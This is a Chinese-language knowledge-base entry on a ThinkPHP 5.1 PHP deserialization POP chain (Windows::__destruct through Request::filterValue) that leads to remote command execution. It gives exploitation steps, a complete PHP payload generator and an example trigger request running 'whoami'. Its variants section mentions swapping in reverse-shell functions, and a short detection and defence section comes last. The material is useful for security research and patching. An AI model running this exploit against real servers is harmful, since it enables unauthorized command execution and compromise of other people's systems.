---
id: web-php-deserialization-thinkphp51-windows-conversion-request-isajax-filtervalue-rce
title: ThinkPHP 5.1 反序列化 POP 链：Windows::__destruct→Pivot/Conversion::__toString→toArray append→Request::__call→isAjax→param→input→filterValue 执行 system
type: scenario
domain: web
path: web/php/deserialization
technique: thinkphp51-windows-conversion-request-filtervalue-pop-chain
aliases:
- ThinkPHP 5.1 POP 链
- TP5.1 反序列化 RCE
- Windows removeFiles file_exists 触发 __toString
- Conversion toArray append visible
- Request __call isAjax param filterValue
- TP5 filter call_user_func system
tags:
- php
- thinkphp
- deserialization
- pop-chain
- magic-method
- destruct
- tostring
- call
- call-user-func
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: ThinkPHP 5.1（原文调试环境 5.1.39 LTS）
verification:
  verified_by: verifier-V736
  verified_at: '2026-11-14T06:45:48+08:00'
  notes: 已对照原文与12图核对：图01 Model.php:27 use model\concern\Conversion / Conversion.php:23 trait；图02 Pivot extends Model；图03 Request.php:327 __call 的 array_key_exists+array_unshift+call_user_func_array；图04 filterValue 的 array_pop+foreach is_callable+call_user_func(,)；图05 input 的 ('' != $name) 与 array_walk_recursive($data,[$this,'filterValue'],$filter)；图06 isAjax 的 param($this->config['var_ajax'])；图07 array_walk_recursive 第三参 userdata 说明；图08 param 的 array_merge($this->param,$this->get(false),...) 与 return input($this->param,...)；图09/11 dump $name 为空串；图10 强调走 if 分支而非 else 的 filterValue；图12 Hackbar POST str=序列化串 + GET ?ghd=whoami 回显 ic4-f1ame\86188，页脚 ThinkPHP V5.1.39 LTS。链、属性可见性与 stub PoC 复核无误。affected_versions=ThinkPHP 5.1（原文调试环境 5.1.39 LTS）与原文标题及页脚一致。dedup：与 TP8 ResourceRegister（Validate::__call→cookie）、KiteCMS（PHAR→Attribute::withAttr）、TP6（withAttr 回调）仅共享 Pivot/Conversion 或 filterValue sink 家族，入口/中段/sink 参数路径均不同链，保留。未执行 PoC；frontmatter 无 sources/source_url（全库惯例）。
---

## 一句话结论

ThinkPHP 5.1 的完整反序列化链从 `think\process\pipes\Windows::__destruct` 起步：`removeFiles()` 对 `$files` 数组元素调用 `file_exists()`，把对象当字符串从而触发 `__toString`；`Model` 通过 `use Conversion` 获得 `__toString→toJson→toArray`，在 `append` 处理中让 `getAttr` 返回一个 `Request` 对象并调用其不存在的 `visible()` 触发 `__call`；`Request::__call` 用 `hook` 把 `visible` 映射到 `isAjax`，再经 `param`→`input` 把攻击者可控的 GET 参数交给 `array_walk_recursive`，最终 `filterValue` 的 `call_user_func($filter, $value)` 以 `filter=system` 执行任意命令。

## 原理

- **入口 `Windows::__destruct`**：`__destruct()` 依次调用 `close()` 与 `removeFiles()`；`removeFiles()` 对 `$this->files` 做 `foreach` 并对每个元素执行 `file_exists($filename)`。`file_exists()` 期待字符串参数，元素若为对象且定义了 `__toString`，PHP 会先把对象转成字符串——这就是把控制流交给任意 `__toString` gadget 的跳板。
- **`Windows→Conversion` 的接法**：`Conversion` 是 trait，被抽象类 `think\Model` 使用；抽象类不能直接实例化，但它的具体子类 `think\model\Pivot` 可以。于是把 `Windows::$files` 设为 `[new Pivot()]`，Pivot 再从 Model 继承 `Conversion` 的 `__toString`。
- **`Conversion::__toString→toArray`**：`__toString` 返回 `toJson()`，后者 `json_encode($this->toArray())`。`toArray` 里当 `append` 非空时遍历 `append as $key => $name`，`$name` 必须是数组才会进入 `$relation = $this->getRelation($key)`；把 `relation` 构造成不含该 key，`getRelation` 返回 null，于是继续 `$relation = $this->getAttr($key)`。
- **`getAttr→getData` 取出 Request**：`getAttr($key)` 调 `getData($key)`，后者在 `data` 数组里按键取值；把 `data[$key]` 设为 `new Request()`，`getAttr` 就返回 Request 对象。随后 `$relation->visible($name)` 调用了 Request 上不存在的 `visible` 方法，进入 `Request::__call('visible', args)`。
- **`__call` 的 hook 桥接**：`__call` 检查 `array_key_exists($method, $this->hook)`，命中后先 `array_unshift($args, $this)` 再 `call_user_func_array($this->hook[$method], $args)`。因为参数被插入了一个 Request 对象，无法把危险函数直接当作 hook 目标；正确做法是把 `hook['visible']` 指向 `[$this, 'isAjax']`，用 isAjax 的方法流程继续往里走。
- **`isAjax→param→input`**：`isAjax($ajax)` 收到的是 Request 对象而非 `true`，于是执行 `$this->param($this->config['var_ajax'])`。`param('')` 首次调用时会 `array_merge($this->param, $this->get(false), $vars, $this->route(false))`，把真实 GET 参数并入 `$this->param`；随后 `return $this->input($this->param, '', $default, $filter)`。`input` 中 `$name` 为空串，跳过 `getData` 查询分支（若 `config['var_ajax']` 非空会提前进入按键取值而走不到危险点，因此必须留空）。
- **`input→filterValue` 落 sink**：`input` 通过 `getFilter($filter, $default)` 把 `$this->filter`（字符串 `system`）转成 `['system', null]`；`is_array($data)` 成立后执行 `array_walk_recursive($data, [$this, 'filterValue'], $filter)`。`filterValue` 先 `array_pop($filters)` 取默认值，再 `foreach` 剩余过滤器，`is_callable('system')` 成立即 `call_user_func('system', $value)`——`$value` 就是攻击者 GET 参数的值，命令得以外带执行。

## 触发条件

- 存在把用户输入直接 `unserialize()` 的入口（原文演示控制器写入 `unserialize($_GET['c'])`；实测时序列化串经 POST 参数 `str` 提交、GET 参数承载命令）。
- 目标为 ThinkPHP 5.1（原文调试环境页脚为 `ThinkPHP V5.1.39 LTS`），且 `think\process\pipes\Windows`、`think\model\Pivot`、`think\Model`、`think\Request` 类存在、属性名与访问级别和本链一致。
- 攻击者能控制序列化串以及至少一个 GET 参数（命令载体）。

## 利用步骤

1. 确认反序列化入口与参数（`unserialize($_GET['c'])`/`$_POST['str']` 等），先用简单对象观察 `var_dump` 与错误信息。
2. 按链构造对象图：`Windows.files = [Pivot]`；`Pivot`（继承 Model）`append = ['任意key' => ['1']]`、`data = ['任意key' => new Request()]`；`Request.hook = ['visible' => [$this, 'isAjax']]`、`filter = 'system'`、`config = ['var_ajax' => '']`。
3. 用与目标同名、同属性可见性的 stub 类（或同版本框架源码）`serialize(new Windows())`，`urlencode` 后提交。
4. GET 传命令参数（如 `?ghd=whoami`），反序列化触发 `Windows` 析构后沿链执行 `system`。
5. 原文在 ThinkPHP 5.1.39 LTS 上得到命令回显（响应中出现 `ic4-f1ame\86188`），证明链路闭合。

## PoC

对象图生成（stub 类名/属性可见性需与目标版本一致；私有属性序列化为 `\0类名\0属性名`）：

```php
<?php
namespace think\process\pipes {
    class Windows {
        private $files;
        public function __construct($files) { $this->files = $files; }
    }
}
namespace think\model {
    class Pivot extends \think\Model {}
}
namespace think {
    abstract class Model {
        protected $append = [];
        private $data = [];
        public function __construct($append, $data) {
            $this->append = $append;
            $this->data = $data;
        }
    }
    class Request {
        protected $hook = [];
        protected $filter = 'system';
        protected $config = ['var_ajax' => ''];
        public function __construct() {
            $this->hook = ['visible' => [$this, 'isAjax']];
        }
    }
}
namespace {
    $request = new \think\Request();
    $pivot = new \think\model\Pivot(['Ic4_F1ame' => ['1']], ['Ic4_F1ame' => $request]);
    $windows = new \think\process\pipes\Windows([$pivot]);
    echo urlencode(serialize($windows));
}
```

触发（入口参数名按目标实际修改）：

```text
GET /index/index/index?ghd=whoami
POST str=<上面生成的 urlencode 序列化串>
```

## 变体与关联

- `Windows::$files` 元素还可以换成其他带 `__toString` 的类，只要能接回 `Conversion`/Model 或别的可组合 gadget；TP5 的另一条已知链走 `Pivot→BelongsTo→Query→Output→Memcache` 到同一个 `Request::filterValue`，见 [[web-php-deserialization-thinkphp-memcached-crlf-session-poison-pivot-system-rce]]。
- TP6/TP8 把入口换成了 Model `__destruct`、ResourceRegister 等，后半段同样落到 `Request` 的 filter 机制，见 [[web-php-deserialization-thinkphp6-model-destruct-tostring-chain]]、[[web-php-deserialization-thinkphp8-resourceregister-pivot-validate-cookie-filtervalue-rce]]。
- 命令无回显时可把 `system` 换成写文件/反弹 shell 的可调用函数；GET 参数的值即 `call_user_func` 的第一个实参。

## 检测与防御

- 禁止对用户输入调用 `unserialize`；必须使用时加 `allowed_classes` 白名单，或用 JSON 等无对象语法。
- 从类库中清理/禁用可组合的高危 gadget（`think\process\pipes\Windows`、`think\model\Pivot`、带 `__toString`/`__call` 的类）；升级到已修复入口的版本。
- 监控请求体中出现 `O:` 序列化特征、`think\process\pipes`、`think\model` 类名；关注响应中异常的命令输出与 `ThinkPHP` 报错页。
- 生产环境关闭调试与详细报错，避免泄露框架版本与调用栈。
